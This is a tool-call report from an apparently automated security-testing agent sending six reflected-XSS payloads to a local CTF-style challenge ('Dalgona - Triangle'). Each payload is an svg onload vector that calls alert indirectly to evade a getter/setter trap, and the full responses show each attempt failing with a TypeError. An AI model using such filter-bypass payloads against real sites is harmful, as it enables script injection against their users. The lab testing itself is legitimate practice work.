# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: bypass_xss_getter_trap_avoidan
- **Call ID**: 3ETFcoFvNi1l9dfzmtSXVU7FIDz

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Csvg/onload=Object.getOwnPropertyDescriptor(window,'alert').value(/XSS/.source)%3E
    /page?name=%22%3E%3Csvg/onload=window.__lookupGetter__('alert').call(window,/XSS/.source)%3E
    /page?name=%22%3E%3Csvg/onload=Reflect.apply(window.alert,window,[/XSS/.source])%3E
    /page?name=%22%3E%3Csvg/onload=(function(a){a.call(this,/XSS/.source)})(window.alert)%3E
    /page?name=%22%3E%3Csvg/onload=window.alert.bind(window)(/XSS/.source)%3E
    /page?name=%22%3E%3Csvg/onload=void%20window.alert(/XSS/.source)%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/6] /page?name=%22%3E%3Csvg/onload=Reflect.apply(window.alert,window,[/XSS/.source])%3E -> Status: 200, Size: 1062 bytes
[info] [2/6] /page?name=%22%3E%3Csvg/onload=window.__lookupGetter__('alert').call(window,/XSS/.source)%3E -> Status: 200, Size: 1071 bytes
[info] [4/6] /page?name=%22%3E%3Csvg/onload=(function(a){a.call(this,/XSS/.source)})(window.alert)%3E -> Status: 200, Size: 1067 bytes
[info] [5/6] /page?name=%22%3E%3Csvg/onload=window.alert.bind(window)(/XSS/.source)%3E -> Status: 200, Size: 1052 bytes
[info] [6/6] /page?name=%22%3E%3Csvg/onload=void%20window.alert(/XSS/.source)%3E -> Status: 200, Size: 1044 bytes
[info] [1/6] /page?name=%22%3E%3Csvg/onload=Object.getOwnPropertyDescriptor(window,'alert').value(/XSS/.source)%3E -> Status: 200, Size: 1080 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #3: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Request #5: Found keyword 'XSS' in response
[info] Request #5: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2773918074.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=%22%3E%3Csvg/onload=Reflect.apply(window.alert,window,[/XSS/.source])%3E
Status: 200
Size: 1062 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:32:17 GMT
Content-Length: 1062


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Reflect.apply(window.alert,window,[/XSS/.source])>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Reflect.apply(window.alert,window,[/XSS/.source])>">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Reflect.apply(window.alert,window,[/XSS/.source])>">
                                                                                                                                               ^~~~           
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Csvg/onload=window.__lookupGetter__('alert').call(window,/XSS/.source)%3E
Status: 200
Size: 1071 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:32:17 GMT
Content-Length: 1071


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.__lookupGetter__('alert').call(window,/XSS/.source)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.__lookupGetter__('alert').call(window,/XSS/.source)>">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.__lookupGetter__('alert').call(window,/XSS/.source)>">
                                                                                                                                                         ^~~~          
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #4 ---
Path: /page?name=%22%3E%3Csvg/onload=(function(a){a.call(this,/XSS/.source)})(window.alert)%3E
Status: 200
Size: 1067 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:32:17 GMT
Content-Length: 1067


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=(function(a){a.call(this,/XSS/.source)})(window.alert)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=(function(a){a.call(this,/XSS/.source)})(window.alert)>">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=(function(a){a.call(this,/XSS/.source)})(window.alert)>">
                                                                                                                                     ^~~~                          
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #5 ---
Path: /page?name=%22%3E%3Csvg/onload=window.alert.bind(window)(/XSS/.source)%3E
Status: 200
Size: 1052 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:32:17 GMT
Content-Length: 1052


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.alert.bind(window)(/XSS/.source)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.alert.bind(window)(/XSS/.source)>">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.alert.bind(window)(/XSS/.source)>">
                                                                                                                                      ^~~~          
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #6 ---
Path: /page?name=%22%3E%3Csvg/onload=void%20window.alert(/XSS/.source)%3E
Status: 200
Size: 1044 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:32:17 GMT
Content-Length: 1044


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=void window.alert(/XSS/.source)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=void window.alert(/XSS/.source)>">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=void window.alert(/XSS/.source)>">
                                                                                                                              ^~~~          
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #1 ---
Path: /page?name=%22%3E%3Csvg/onload=Object.getOwnPropertyDescriptor(window,'alert').value(/XSS/.source)%3E
Status: 200
Size: 1080 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:32:17 GMT
Content-Length: 1080


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Object.getOwnPropertyDescriptor(window,'alert').value(/XSS/.source)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Object.getOwnPropertyDescriptor(window,'alert').value(/XSS/.source)>">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Object.getOwnPropertyDescriptor(window,'alert').value(/XSS/.source)>">
                                                                                                                                                                  ^~~~          
  24 |                 </form>
  25 |             </div>
  26 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=%22%3E%3Csvg/onload=Reflect.apply(...   200      1062      
[info] 2      /page?name=%22%3E%3Csvg/onload=window.__looku...   200      1071      
[info] 4      /page?name=%22%3E%3Csvg/onload=(function(a){a...   200      1067      
[info] 5      /page?name=%22%3E%3Csvg/onload=window.alert.b...   200      1052      
[info] 6      /page?name=%22%3E%3Csvg/onload=void%20window....   200      1044      
[info] 1      /page?name=%22%3E%3Csvg/onload=Object.getOwnP...   200      1080      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
